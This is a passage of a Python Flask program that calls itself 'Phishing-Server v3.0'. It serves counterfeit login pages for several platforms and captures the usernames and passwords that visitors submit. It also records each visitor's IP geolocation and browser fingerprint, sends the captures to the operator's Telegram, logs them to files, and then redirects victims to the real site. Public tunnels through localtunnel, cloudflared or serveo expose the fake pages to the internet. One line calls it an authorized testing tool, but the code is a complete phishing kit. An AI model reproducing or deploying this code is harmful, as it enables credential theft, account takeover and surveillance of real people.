    return ip or '0.0.0.0'

def get_geo_info(ip_address: str) -> Optional[Dict]:
    """Get geolocation data for an IP address"""
    try:
        r = http_requests.get(
            f"http://ip-api.com/json/{ip_address}",
            params={
                "fields": "status,country,countryCode,city,region,regionName,isp,org,as,asname,lat,lon,timezone,zip,query,mobile,proxy,hosting"
            },
            timeout=3
        )
        data = r.json()
        if data.get("status") == "success":
            return data
    except:
        pass
    return None

def get_browser_fingerprint() -> Dict:
    """Collect browser fingerprint data"""
    ua_string = request.headers.get('User-Agent', 'Unknown')
    
    try:
        ua = ua_parse(ua_string)
        browser_info = {
            "browser": ua.browser.family,
            "browser_version": ua.browser.version_string,
            "os": ua.os.family,
            "os_version": ua.os.version_string,
            "device": ua.device.family,
            "is_mobile": ua.is_mobile,
            "is_tablet": ua.is_tablet,
            "is_pc": ua.is_pc,
        }
    except:
        browser_info = {
            "browser": "Unknown",
            "browser_version": "Unknown",
            "os": "Unknown",
            "os_version": "Unknown",
            "device": "Unknown",
            "is_mobile": False,
            "is_tablet": False,
            "is_pc": True,
        }
    
    fingerprint = {
        "user_agent": ua_string[:200],
        "browser_info": browser_info,
        "accept_language": request.headers.get('Accept-Language', 'Unknown'),
        "accept_encoding": request.headers.get('Accept-Encoding', 'Unknown'),
        "sec_ch_ua": request.headers.get('Sec-CH-UA', 'Unknown'),
        "sec_ch_ua_platform": request.headers.get('Sec-CH-UA-Platform', 'Unknown'),
        "sec_ch_ua_mobile": request.headers.get('Sec-CH-UA-Mobile', 'Unknown'),
        "dnt": request.headers.get('DNT', '0'),
        "referer": request.headers.get('Referer', 'Direct'),
        "origin": request.headers.get('Origin', 'Direct'),
        "screen_resolution": request.cookies.get('screen_res', 'Unknown'),
    }
    return fingerprint

def get_timestamp() -> str:
    """Get current UTC timestamp"""
    return datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC")

def generate_session_id() -> str:
    """Generate unique session ID"""
    return uuid.uuid4().hex[:16]

def html_escape(text: str) -> str:
    """Escape HTML special characters"""
    if not text:
        return ""
    text = str(text)
    text = text.replace('&', '&amp;')
    text = text.replace('<', '&lt;')
    text = text.replace('>', '&gt;')
    text = text.replace('"', '&quot;')
    text = text.replace("'", '&#x27;')
    return text

def is_ip_banned(ip: str) -> bool:
    """Check if an IP is banned"""
    if ip in BANNED_IPS:
        ban_time = BANNED_IPS[ip]
        if datetime.utcnow() < ban_time:
            return True
        else:
            del BANNED_IPS[ip]
    return False

def ban_ip(ip: str, duration: int = 3600):
    """Ban an IP address"""
    BANNED_IPS[ip] = datetime.utcnow() + timedelta(seconds=duration)
    logger.warning(f"IP banned: {ip} for {duration} seconds")

# ──────────────────────────────────────────────────────────
# 📄 FLASK APPLICATION
# ──────────────────────────────────────────────────────────

app = Flask(__name__)
app.secret_key = os.urandom(32).hex()
app.wsgi_app = ProxyFix(app.wsgi_app)
CORS(app)

# ──────────────────────────────────────────────────────────
# 🚦 FLASK ROUTES
# ──────────────────────────────────────────────────────────

@app.before_request
def block_banned_ips():
    """Block banned IPs"""
    if request.path.startswith('/static/') or request.path.startswith('/api/'):
        return
    
    ip = get_client_ip()
    if is_ip_banned(ip):
        abort(403, "Access denied. You have been banned.")

@app.route('/')
def index():
    """Root route — redirect to current platform or show error"""
    if CURRENT_PLATFORM and CURRENT_PLATFORM in PLATFORMS:
        return redirect(url_for('login_page', platform=CURRENT_PLATFORM))
    return render_template_string("""
<!DOCTYPE html>
<html>
<head><title>Server Running</title></head>
<body style="font-family: sans-serif; text-align: center; padding: 50px;">
    <h1>🟢 Server is Running</h1>
    <p>Select a platform from the CLI menu.</p>
    <p style="color: #666; font-size: 14px;">Phishing-Server v3.0</p>
</body>
</html>
"""), 200

@app.route('/<platform>')
def login_page(platform: str):
    """Serve login page for specified platform"""
    global CURRENT_PLATFORM
    
    if platform not in PLATFORMS:
        if CURRENT_PLATFORM and CURRENT_PLATFORM in PLATFORMS:
            return redirect(url_for('login_page', platform=CURRENT_PLATFORM))
        abort(404)
    
    CURRENT_PLATFORM = platform
    p = PLATFORMS[platform]
    
    # Get template context
    context = {
        "platform_name": p["name"],
        "platform_emoji": p["emoji"],
        "platform_key": platform,
        "accent_color": p["accent"],
        "fields": p["fields"],
        "field_labels": p["field_labels"],
        "placeholder_text": p.get("placeholder", ""),
        "form_action": url_for('capture_credentials', platform=platform),
        "current_year": datetime.utcnow().year,
        "server_version": "3.0",
        "bg_color": p.get("bg_color", "#ffffff"),
        "redirect_url": p["redirect"],
        "description": p.get("description", ""),
    }
    
    return render_template(p["template"], **context)

@app.route('/capture/<platform>', methods=['POST'])
def capture_credentials(platform: str):
    """Handle credential capture"""
    if platform not in PLATFORMS:
        abort(404)
    
    p = PLATFORMS[platform]
    client_ip = get_client_ip()
    
    # Rate limiting
    LOGIN_ATTEMPTS[client_ip] += 1
    if LOGIN_ATTEMPTS[client_ip] > app_config.max_login_attempts:
        ban_ip(client_ip, app_config.ban_duration)
        logger.warning(f"Rate limit exceeded for {client_ip}")
        abort(429, "Too many login attempts. Try again later.")
    
    # Extract credentials
    credentials = {}
    for field in p["fields"]:
        credentials[field] = request.form.get(field, '').strip()
    
    # Validate
    if not any(credentials.values()):
        return redirect(url_for('login_page', platform=platform))
    
    # Collect forensics
    geo_data = get_geo_info(client_ip)
    fingerprint = get_browser_fingerprint()
    timestamp = get_timestamp()
    session_id = generate_session_id()
    
    # Build credential display
    cred_lines = []
    for field, value in credentials.items():
        if value:
            cred_lines.append(f"<b>{field.title()}:</b> <code>{html_escape(value)}</code>")
    
    # Build Telegram message
    tg_message = (
        f"<b>🔴 CREDENTIALS CAPTURED</b>\n"
        f"<b>Platform:</b> {p['emoji']} {p['name']}\n"
        f"<b>Session:</b> #{session_id}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"{chr(10).join(cred_lines)}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<b>Time:</b> {timestamp}\n"
        f"<b>IP:</b> <code>{client_ip}</code>\n"
    )
    
    if geo_data:
        tg_message += (
            f"<b>Country:</b> {geo_data.get('country', '?')}\n"
            f"<b>City:</b> {geo_data.get('city', '?')}\n"
            f"<b>Region:</b> {geo_data.get('regionName', '?')}\n"
            f"<b>ISP:</b> {geo_data.get('isp', geo_data.get('org', '?'))}\n"
            f"<b>Coordinates:</b> {geo_data.get('lat','?')}, {geo_data.get('lon','?')}\n"
            f"<b>Proxy/VPN:</b> {'Yes' if geo_data.get('proxy') else 'No'}\n"
        )
    
    tg_message += (
        f"<b>UA:</b> <code>{fingerprint['user_agent'][:80]}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━"
    )
    
    # Send to Telegram
    tg_send(tg_message)
    
    # Console output
    safe_print(f"\n{Fore.RED}{'='*70}{Style.RESET_ALL}")
    safe_print(f"{Fore.RED}  🔴 CREDENTIALS CAPTURED [{p['emoji']} {p['name']}] | #{session_id}{Style.RESET_ALL}")
    safe_print(f"{Fore.RED}{'='*70}{Style.RESET_ALL}")
    for field, value in credentials.items():
        if value:
            safe_print(f"  {Fore.YELLOW}{field.title():<10}:{Style.RESET_ALL} {value}")
    safe_print(f"  {Fore.YELLOW}IP:{Style.RESET_ALL}          {client_ip}")
    if geo_data:
        safe_print(f"  {Fore.YELLOW}Location:{Style.RESET_ALL}    {geo_data.get('city','?')}, {geo_data.get('country','?')}")
        safe_print(f"  {Fore.YELLOW}ISP:{Style.RESET_ALL}         {geo_data.get('isp', geo_data.get('org', '?'))}")
    safe_print(f"  {Fore.YELLOW}Timestamp:{Style.RESET_ALL}   {timestamp}")
    safe_print(f"{Fore.RED}{'='*70}{Style.RESET_ALL}\n")
    
    # Build log entry
    log_entry = {
        "session_id": session_id,
        "timestamp": timestamp,
        "platform": p['name'],
        "ip_address": client_ip,
        "geo": geo_data or {},
        "fingerprint": fingerprint,
        "credentials": credentials,
        "user_agent": fingerprint['user_agent'],
        "referer": request.headers.get('Referer', 'Direct'),
    }
    
    # Write to daily JSONL log
    date_str = datetime.utcnow().strftime('%Y%m%d')
    log_file_path = os.path.join(CAPTURE_DIR, f"credentials_{date_str}.jsonl")
    try:
        with open(log_file_path, "a", encoding='utf-8') as f:
            f.write(json.dumps(log_entry, ensure_ascii=False) + "\n")
    except Exception as e:
        logger.error(f"Failed to write log: {e}")
    
    # Write individual session file
    session_file_path = os.path.join(CAPTURE_DIR, f"session_{session_id}.json")
    try:
        with open(session_file_path, "w", encoding='utf-8') as f:
            json.dump(log_entry, f, indent=2, ensure_ascii=False)
    except Exception as e:
        logger.error(f"Failed to write session file: {e}")
    
    # Redirect to redirect page
    return redirect(url_for('redirect_page', platform=platform))

@app.route('/redirect/<platform>')
def redirect_page(platform: str):
    """Show redirect page then auto-redirect to real site"""
    if platform not in PLATFORMS:
        abort(404)
    
    p = PLATFORMS[platform]
    context = {
        "platform_name": p["name"],
        "platform_emoji": p["emoji"],
        "redirect_url": p["redirect"],
        "accent_color": p["accent"],
    }
    
    response = make_response(render_template('redirect.html', **context))
    response.headers['Refresh'] = f'3; url={p["redirect"]}'
    return response

@app.route('/static/<path:filename>')
def serve_static(filename: str):
    """Serve static files"""
    return send_from_directory('static', filename)

@app.route('/api/status')
def api_status():
    """API endpoint for server status"""
    active_platform = None
    if CURRENT_PLATFORM and CURRENT_PLATFORM in PLATFORMS:
        active_platform = {
            "key": CURRENT_PLATFORM,
            "name": PLATFORMS[CURRENT_PLATFORM]["name"],
            "emoji": PLATFORMS[CURRENT_PLATFORM]["emoji"],
        }
    
    return jsonify({
        "status": "running",
        "version": app_config.server_version,
        "uptime_seconds": int((datetime.utcnow() - SERVER_START_TIME).total_seconds()),
        "server_time": datetime.utcnow().isoformat(),
        "active_platform": active_platform,
        "platforms_available": list(PLATFORMS.keys()),
        "telegram_configured": bool(TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID),
        "tunnel_url": TUNNEL_URL,
        "local_port": LOCAL_PORT,
        "captured_count": len([f for f in os.listdir(CAPTURE_DIR) if f.startswith('credentials_')]),
        "banned_ips": len(BANNED_IPS),
    })

@app.route('/api/stats')
def api_stats():
    """Get capture statistics"""
    stats = {
        "total_sessions": 0,
        "platforms": {},
        "last_24h": 0,
        "unique_ips": set(),
    }
    
    for filename in os.listdir(CAPTURE_DIR):
        if filename.startswith('credentials_') and filename.endswith('.jsonl'):
            try:
                with open(os.path.join(CAPTURE_DIR, filename), 'r', encoding='utf-8') as f:
                    for line in f:
                        try:
                            data = json.loads(line.strip())
                            stats["total_sessions"] += 1
                            platform = data.get("platform", "Unknown")
                            stats["platforms"][platform] = stats["platforms"].get(platform, 0) + 1
                            stats["unique_ips"].add(data.get("ip_address", ""))
                            
                            # Check last 24h
                            ts = data.get("timestamp", "")
                            if "UTC" in ts:
                                try:
                                    dt = datetime.strptime(ts.replace(" UTC", ""), "%Y-%m-%d %H:%M:%S")
                                    if (datetime.utcnow() - dt).total_seconds() < 86400:
                                        stats["last_24h"] += 1
                                except:
                                    pass
                        except:
                            continue
            except:
                continue
    
    stats["unique_ips"] = len(stats["unique_ips"])
    return jsonify(stats)

@app.errorhandler(403)
def forbidden(e):
    """Handle 403 errors"""
    return jsonify({"error": "Access denied", "message": str(e)}), 403

@app.errorhandler(404)
def not_found(e):
    """Handle 404 errors"""
    if CURRENT_PLATFORM and CURRENT_PLATFORM in PLATFORMS:
        return redirect(url_for('login_page', platform=CURRENT_PLATFORM))
    return "404 - Not Found", 404

@app.errorhandler(429)
def rate_limit(e):
    """Handle 429 errors"""
    return jsonify({"error": "Too many requests", "message": str(e)}), 429

@app.errorhandler(500)
def server_error(e):
    """Handle 500 errors"""
    logger.error(f"Server error: {e}")
    return jsonify({"error": "Internal server error"}), 500

# ──────────────────────────────────────────────────────────
# 🌐 TUNNEL MANAGEMENT
# ──────────────────────────────────────────────────────────

def start_tunnel(port: int) -> Optional[str]:
    """Start a public tunnel"""
    global TUNNEL_PROCESS, TUNNEL_URL
    
    if not app_config.tunnel_enabled:
        logger.info("Tunnel disabled in config.")
        return None
    
    safe_print(f"\n  {Fore.YELLOW}[🔗] Creating public tunnel on port {port}...{Style.RESET_ALL}")
    
    # Method 1: Try localtunnel via npx
    try:
        logger.info("Trying localtunnel...")
        proc = subprocess.Popen(
            ["npx", "--yes", "localtunnel", "--port", str(port)],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
            encoding='utf-8'
        )
        
        for i in range(40):
            line = proc.stdout.readline()
            if not line:
                break
            urls = re.findall(r'https://[a-zA-Z0-9.-]+\.loca\.lt', line)
            if urls:
                TUNNEL_URL = urls[0].rstrip('.')
                TUNNEL_PROCESS = proc
                logger.success(f"Tunnel: {TUNNEL_URL}")
                return TUNNEL_URL
            time.sleep(0.5)
        
        proc.terminate()
        logger.warning("localtunnel failed, trying cloudflared...")
    except FileNotFoundError:
        logger.warning("npx not found, trying cloudflared...")
    except Exception as e:
        logger.warning(f"localtunnel error: {e}")
    
    # Method 2: Try cloudflared
    try:
        logger.info("Trying cloudflared tunnel...")
        proc = subprocess.Popen(
            ["cloudflared", "tunnel", "--url", f"http://localhost:{port}"],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
            encoding='utf-8'
        )
        
        for i in range(60):
            line = proc.stdout.readline()
            if not line:
                break
            urls = re.findall(r'https://[a-zA-Z0-9.-]+\.trycloudflare\.com', line)
            if urls:
                TUNNEL_URL = urls[0]
                TUNNEL_PROCESS = proc
                logger.success(f"Tunnel: {TUNNEL_URL}")
                return TUNNEL_URL
            time.sleep(0.5)
        
        proc.terminate()
        logger.warning("cloudflared tunnel failed.")
    except FileNotFoundError:
        logger.warning("cloudflared not found.")
    except Exception as e:
        logger.warning(f"cloudflared error: {e}")
    
    # Method 3: Try serveo.net
    try:
        logger.info("Trying serveo.net (SSH tunnel)...")
        subdomain = f"phish{random.randint(1000, 9999)}"
        proc = subprocess.Popen(
            ["ssh", "-o", "StrictHostKeyChecking=no",
             "-o", "ServerAliveInterval=30",
             "-R", f"{subdomain}:80:localhost:{port}",
             "serveo.net"],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
            encoding='utf-8'
        )
        
        for i in range(30):
            line = proc.stdout.readline()
            if not line:
                break
            urls = re.findall(r'https://[^\s]+', line)
            if urls:
                TUNNEL_URL = urls[0]
                TUNNEL_PROCESS = proc
                logger.success(f"Tunnel: {TUNNEL_URL}")
                return TUNNEL_URL
            time.sleep(1)
        
        proc.terminate()
    except Exception as e:
        logger.warning(f"serveo error: {e}")
    
    logger.warning("No tunnel could be established.")
    logger.info("Use ngrok manually: ngrok http {port}")
    TUNNEL_URL = None
    return None

def stop_tunnel():
    """Stop the tunnel process"""
    global TUNNEL_PROCESS, TUNNEL_URL
    if TUNNEL_PROCESS:
        try:
            TUNNEL_PROCESS.terminate()
        except:
            try:
                TUNNEL_PROCESS.kill()
            except:
                pass
        TUNNEL_PROCESS = None
        TUNNEL_URL = None

# ──────────────────────────────────────────────────────────
# 🎯 PLATFORM SESSION
# ──────────────────────────────────────────────────────────

def start_platform_session(platform_key: str):
    """Start isolated session for a platform"""
    global CURRENT_PLATFORM, TUNNEL_URL, SERVER_RUNNING
    
    CURRENT_PLATFORM = platform_key
    p = PLATFORMS[platform_key]
    
    # Start tunnel
    TUNNEL_URL = start_tunnel(LOCAL_PORT)
    
    # Notify Telegram
    if TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID:
        msg = (
            f"<b>🟢 ACTIVE SESSION STARTED</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"<b>Platform:</b> {p['emoji']} {p['name']}\n"
            f"<b>Status:</b> ISOLATED MODE\n"
            f"<b>Local:</b> <code>http://localhost:{LOCAL_PORT}/{platform_key}</code>\n"
        )
        if TUNNEL_URL:
            msg += f"<b>Public:</b> <code>{TUNNEL_URL}/{platform_key}</code>\n"
        msg += f"━━━━━━━━━━━━━━━━━━━━━━\n<i>All other pages blocked.</i>"
        tg_send(msg)
    
    # Show dashboard
    print_active_dashboard(platform_key)
    
    # Open browser
    if app_config.auto_open_browser:
        try:
            webbrowser.open(f"http://localhost:{LOCAL_PORT}/{platform_key}")
        except:
            pass
    
    safe_print("")
    logger.info(f"Server is running on http://localhost:{LOCAL_PORT}/{platform_key}")
    if TUNNEL_URL:
        logger.info(f"Public URL: {TUNNEL_URL}/{platform_key}")
    safe_print("")
    logger.info("Commands: [S]top | [Q]uit | [R]efresh | [L]og | [H]elp")
    safe_print("")
    
    # Command loop
    SERVER_RUNNING = True
    while SERVER_RUNNING:
        try:
            cmd = input(f"  {Fore.YELLOW}[phish]{Style.RESET_ALL} ").strip().lower()
            
            if cmd in ["s", "stop", "back"]:
                SERVER_RUNNING = False
                stop_tunnel()
                if TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID:
                    tg_send(f"<b>🛑 SESSION STOPPED</b>\n{p['emoji']} {p['name']} server stopped.")
                safe_print("")
                logger.success("Server stopped. Returning to menu...")
                time.sleep(1.5)
                return
            
            elif cmd in ["q", "quit", "exit"]:
                stop_tunnel()
                if TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID:
                    tg_send("<b>🛑 SERVER SHUTDOWN</b>\nPhishing-Server stopped by user.")
                safe_print("")
                logger.success("Goodbye!")
                os._exit(0)
            
            elif cmd in ["r", "refresh"]:
                print_active_dashboard(platform_key)
            
            elif cmd in ["l", "log"]:
                # Show recent captures
                safe_print(f"\n{Fore.CYAN}Recent Captures:{Style.RESET_ALL}")
                recent_files = sorted(
                    [f for f in os.listdir(CAPTURE_DIR) if f.startswith('credentials_')],
                    reverse=True
                )[:3]
                for f in recent_files:
                    try:
                        with open(os.path.join(CAPTURE_DIR, f), 'r', encoding='utf-8') as log_file:
                            lines = log_file.readlines()
                            safe_print(f"  {Fore.YELLOW}{f}:{Style.RESET_ALL} {len(lines)} captures")
                    except:
                        pass
                safe_print("")
            
            elif cmd in ["h", "help"]:
                safe_print(f"""
  {Fore.CYAN}Commands:{Style.RESET_ALL}
    {Fore.YELLOW}s, stop, back{Style.RESET_ALL}  → Stop server, return to menu
    {Fore.YELLOW}q, quit, exit{Style.RESET_ALL}  → Quit completely
    {Fore.YELLOW}r, refresh{Style.RESET_ALL}      → Refresh dashboard
    {Fore.YELLOW}l, log{Style.RESET_ALL}          → Show recent captures
    {Fore.YELLOW}h, help{Style.RESET_ALL}          → Show this help
                """)
            else:
                logger.error("Unknown command. Type 'h' for help.")
                
        except KeyboardInterrupt:
            SERVER_RUNNING = False
            stop_tunnel()
            safe_print("")
            logger.success("Interrupted. Returning to menu...")
            time.sleep(1)
            return
        except EOFError:
            SERVER_RUNNING = False
            stop_tunnel()
            return

# ──────────────────────────────────────────────────────────
# 📊 STATS VIEW
# ──────────────────────────────────────────────────────────

def view_stats():
    """View captured data statistics"""
    clear_screen()
    print_banner()
    
    safe_print(f"{Fore.CYAN}╔══════════════════════════════════════════════════════════╗")
    safe_print(f"║   📊 CAPTURED DATA STATISTICS                           ║")
    safe_print(f"╚══════════════════════════════════════════════════════════╝{Style.RESET_ALL}")
    safe_print("")
    
    total = 0
    platforms = defaultdict(int)
    unique_ips = set()
    last_24h = 0
    
    for filename in os.listdir(CAPTURE_DIR):
        if filename.startswith('credentials_') and filename.endswith('.jsonl'):
            try:
                with open(os.path.join(CAPTURE_DIR, filename), 'r', encoding='utf-8') as f:
                    for line in f:
                        try:
                            data = json.loads(line.strip())
                            total += 1
                            platform = data.get("platform", "Unknown")
                            platforms[platform] += 1
                            unique_ips.add(data.get("ip_address", ""))
                            
                            # Check last 24h
                            ts = data.get("timestamp", "")
                            if "UTC" in ts:
                                try:
                                    dt = datetime.strptime(ts.replace(" UTC", ""), "%Y-%m-%d %H:%M:%S")
                                    if (datetime.utcnow() - dt).total_seconds() < 86400:
                                        last_24h += 1
                                except:
                                    pass
                        except:
                            continue
            except:
                continue
    
    safe_print(f"  {Fore.CYAN}Total Captures:{Style.RESET_ALL} {total}")
    safe_print(f"  {Fore.CYAN}Last 24 Hours:{Style.RESET_ALL} {last_24h}")
    safe_print(f"  {Fore.CYAN}Unique IPs:{Style.RESET_ALL} {len(unique_ips)}")
    safe_print("")
    
    if platforms:
        safe_print(f"  {Fore.CYAN}Breakdown by Platform:{Style.RESET_ALL}")
        for platform, count in sorted(platforms.items(), key=lambda x: x[1], reverse=True):
            safe_print(f"    {Fore.YELLOW}{platform}:{Style.RESET_ALL} {count}")
    else:
        safe_print(f"  {Fore.YELLOW}No captures yet.{Style.RESET_ALL}")
    
    safe_print("")
    wait_for_enter()

# ──────────────────────────────────────────────────────────
# 🔧 SETTINGS
# ──────────────────────────────────────────────────────────

def show_settings():
    """Show and edit server settings"""
    global app_config, LOCAL_PORT
    
    clear_screen()
    print_banner()
    
    safe_print(f"{Fore.CYAN}╔══════════════════════════════════════════════════════════╗")
    safe_print(f"║   🔧 SERVER SETTINGS                                      ║")
    safe_print(f"╚══════════════════════════════════════════════════════════╝{Style.RESET_ALL}")
    safe_print("")
    
    safe_print(f"  {Fore.CYAN}Current Settings:{Style.RESET_ALL}")
    safe_print(f"    {Fore.YELLOW}Port:{Style.RESET_ALL} {app_config.port}")
    safe_print(f"    {Fore.YELLOW}Debug:{Style.RESET_ALL} {app_config.debug}")
    safe_print(f"    {Fore.YELLOW}Tunnel Enabled:{Style.RESET_ALL} {app_config.tunnel_enabled}")
    safe_print(f"    {Fore.YELLOW}Auto Open Browser:{Style.RESET_ALL} {app_config.auto_open_browser}")
    safe_print(f"    {Fore.YELLOW}Max Login Attempts:{Style.RESET_ALL} {app_config.max_login_attempts}")
    safe_print(f"    {Fore.YELLOW}Ban Duration (s):{Style.RESET_ALL} {app_config.ban_duration}")
    safe_print(f"    {Fore.YELLOW}Session Timeout (s):{Style.RESET_ALL} {app_config.session_timeout}")
    safe_print("")
    
    if confirm_action("Edit settings?"):
        try:
            new_port = input(f"  {Fore.CYAN}Port [{app_config.port}]: {Style.RESET_ALL}").strip()
            if new_port:
                app_config.port = int(new_port)
                LOCAL_PORT = app_config.port
            
            tunnel_str = input(f"  {Fore.CYAN}Tunnel Enabled [y/n] ({app_config.tunnel_enabled}): {Style.RESET_ALL}").strip().lower()
            if tunnel_str:
                app_config.tunnel_enabled = tunnel_str == 'y'
            
            browser_str = input(f"  {Fore.CYAN}Auto Open Browser [y/n] ({app_config.auto_open_browser}): {Style.RESET_ALL}").strip().lower()
            if browser_str:
                app_config.auto_open_browser = browser_str == 'y'
            
            attempts = input(f"  {Fore.CYAN}Max Login Attempts [{app_config.max_login_attempts}]: {Style.RESET_ALL}").strip()
            if attempts:
                app_config.max_login_attempts = int(attempts)
            
            ban_dur = input(f"  {Fore.CYAN}Ban Duration (seconds) [{app_config.ban_duration}]: {Style.RESET_ALL}").strip()
            if ban_dur:
                app_config.ban_duration = int(ban_dur)
            
            app_config.save()
            logger.success("Settings saved!")
        except Exception as e:
            logger.error(f"Error updating settings: {e}")
    
    wait_for_enter()

# ──────────────────────────────────────────────────────────
# 🌐 TUNNEL STATUS
# ──────────────────────────────────────────────────────────

def show_tunnel_status():
    """Show tunnel status and options"""
    clear_screen()
    print_banner()
    
    safe_print(f"{Fore.CYAN}╔══════════════════════════════════════════════════════════╗")
    safe_print(f"║   🌐 TUNNEL STATUS                                        ║")
    safe_print(f"╚══════════════════════════════════════════════════════════╝{Style.RESET_ALL}")
    safe_print("")
    
    if TUNNEL_URL:
        safe_print(f"  {Fore.GREEN}✓ Tunnel Active{Style.RESET_ALL}")
        safe_print(f"  {Fore.CYAN}URL:{Style.RESET_ALL} {TUNNEL_URL}")
        if CURRENT_PLATFORM:
            safe_print(f"  {Fore.CYAN}Platform URL:{Style.RESET_ALL} {TUNNEL_URL}/{CURRENT_PLATFORM}")
    else:
        safe_print(f"  {Fore.YELLOW}⚠ No Active Tunnel{Style.RESET_ALL}")
        safe_print(f"  {Fore.CYAN}Local URL:{Style.RESET_ALL} http://localhost:{LOCAL_PORT}")
        if CURRENT_PLATFORM:
            safe_print(f"  {Fore.CYAN}Platform URL:{Style.RESET_ALL} http://localhost:{LOCAL_PORT}/{CURRENT_PLATFORM}")
    
    safe_print("")
    if confirm_action("Try to establish a tunnel?"):
        if CURRENT_PLATFORM:
            start_tunnel(LOCAL_PORT)
            if TUNNEL_URL:
                logger.success(f"Tunnel created: {TUNNEL_URL}")
            else:
                logger.error("Could not create tunnel.")
        else:
            logger.warning("No platform selected. Start a platform first.")
    
    wait_for_enter()

# ──────────────────────────────────────────────────────────
# 🚀 CLI MENU LOOP
# ──────────────────────────────────────────────────────────

def cli_menu_loop():
    """Main CLI menu loop"""
    while True:
        print_main_menu()
        
        try:
            choice = input(f"  {Fore.YELLOW}[?]{Style.RESET_ALL} Choose option: ").strip().upper()
        except (EOFError, KeyboardInterrupt):
            safe_print("")
            logger.success("Goodbye!")
            break
        
        if choice == "Q":
            safe_print("")
            logger.success("Goodbye!")
            if TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID:
                tg_send("<b>🛑 SERVER SHUTDOWN</b>\nUser quit the application.")
            os._exit(0)
        
        elif choice == "1":
            show_telegram_bot_guide()
        
        elif choice == "2":
            configure_telegram()
        
        elif choice == "3":
            # Check if Telegram is configured
            if not TELEGRAM_BOT_TOKEN or not TELEGRAM_CHAT_ID:
                safe_print("")
                logger.warning("Telegram not configured yet!")
                logger.warning("Please configure Telegram first (option 2).")
                wait_for_enter()
                continue
            
            # Show platform menu
            while True:
                print_platform_menu()
                
                try:
                    plat_choice = input(f"  {Fore.YELLOW}[?]{Style.RESET_ALL} Choose platform: ").strip()
                except (EOFError, KeyboardInterrupt):
                    break
                
                if plat_choice.upper() == "Q":
                    break
                
                if plat_choice in MENU_TO_PLATFORM:
                    platform_key = MENU_TO_PLATFORM[plat_choice]
                    p = PLATFORMS[platform_key]
                    
                    safe_print("")
                    logger.info(f"Selected: {p['emoji']} {p['name']}")
                    logger.info(f"Route: /{platform_key}")
                    logger.info("Isolated mode — only this platform will be served")
                    safe_print("")
                    
                    if confirm_action(f"Start {p['name']} session?"):
                        start_platform_session(platform_key)
                else:
                    safe_print("")
                    logger.error("Invalid option. Try again.")
                    time.sleep(1)
        
        elif choice == "4":
            view_stats()
        
        elif choice == "5":
            show_settings()
        
        elif choice == "6":
            show_tunnel_status()
        
        else:
            safe_print("")
            logger.error("Invalid option. Try again.")
            time.sleep(1)

# ──────────────────────────────────────────────────────────
# ✅ MAIN ENTRY POINT
# ──────────────────────────────────────────────────────────

def main():
    """Main entry point"""
    global LOCAL_PORT, SERVER_START_TIME, SERVER_RUNNING, app_config
    
    parser = argparse.ArgumentParser(
        description='Phishing-Server v3.0 — Ultimate Isolated Phishing Engine',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python server.py                    # Start with default settings
  python server.py --port 5000        # Run on port 5000
  python server.py --no-tunnel        # Disable tunnel
  python server.py --reset-config     # Reset configuration
        """
    )
    parser.add_argument('--port', type=int, help='Port to run on (default: from config)')
    parser.add_argument('--no-tunnel', action='store_true', help='Disable tunnel')
    parser.add_argument('--reset-config', action='store_true', help='Reset configuration')
    parser.add_argument('--debug', action='store_true', help='Enable debug mode')
    
    args = parser.parse_args()
    
    # Handle reset config
    if args.reset_config:
        if os.path.exists(CONFIG_FILE):
            os.remove(CONFIG_FILE)
            logger.success("Configuration reset. Please reconfigure.")
        else:
            logger.warning("No configuration file found.")
        return
    
    # Override config with args
    if args.port:
        LOCAL_PORT = args.port
        app_config.port = args.port
    if args.no_tunnel:
        app_config.tunnel_enabled = False
    if args.debug:
        app_config.debug = True
    
    SERVER_START_TIME = datetime.utcnow()
    
    clear_screen()
    print_banner()
    
    logger.info("Welcome to Phishing-Server v3.0 — Ultimate Edition!")
    logger.info("This is an authorized penetration testing tool.")
    logger.info("Every captured credential is sent to your Telegram in real-time.")
    logger.info(f"Configuration: {CONFIG_FILE}")
    safe_print("")
    
    # Check if Telegram is configured
    if not TELEGRAM_BOT_TOKEN or not TELEGRAM_CHAT_ID:
        logger.warning("Telegram not configured!")
        logger.info("Please configure Telegram (option 2 in menu).")
        safe_print("")
    else:
        logger.success("Telegram configuration loaded from .env file!")
    
    # Start CLI menu in a separate thread
    menu_thread = threading.Thread(target=cli_menu_loop, daemon=True)
    menu_thread.start()
    
    # Start Flask server
    SERVER_RUNNING = True
    try:
        app.run(
            host='0.0.0.0',
            port=LOCAL_PORT,
            debug=app_config.debug,
            threaded=True,
            use_reloader=False
        )
    except KeyboardInterrupt:
        safe_print("")
        logger.success("Shutting down...")
        stop_tunnel()
        sys.exit(0)
    except Exception as e:
        logger.error(f"Fatal error: {e}")
        stop_tunnel()
        sys.exit(1)

if __name__ == '__main__':
    main()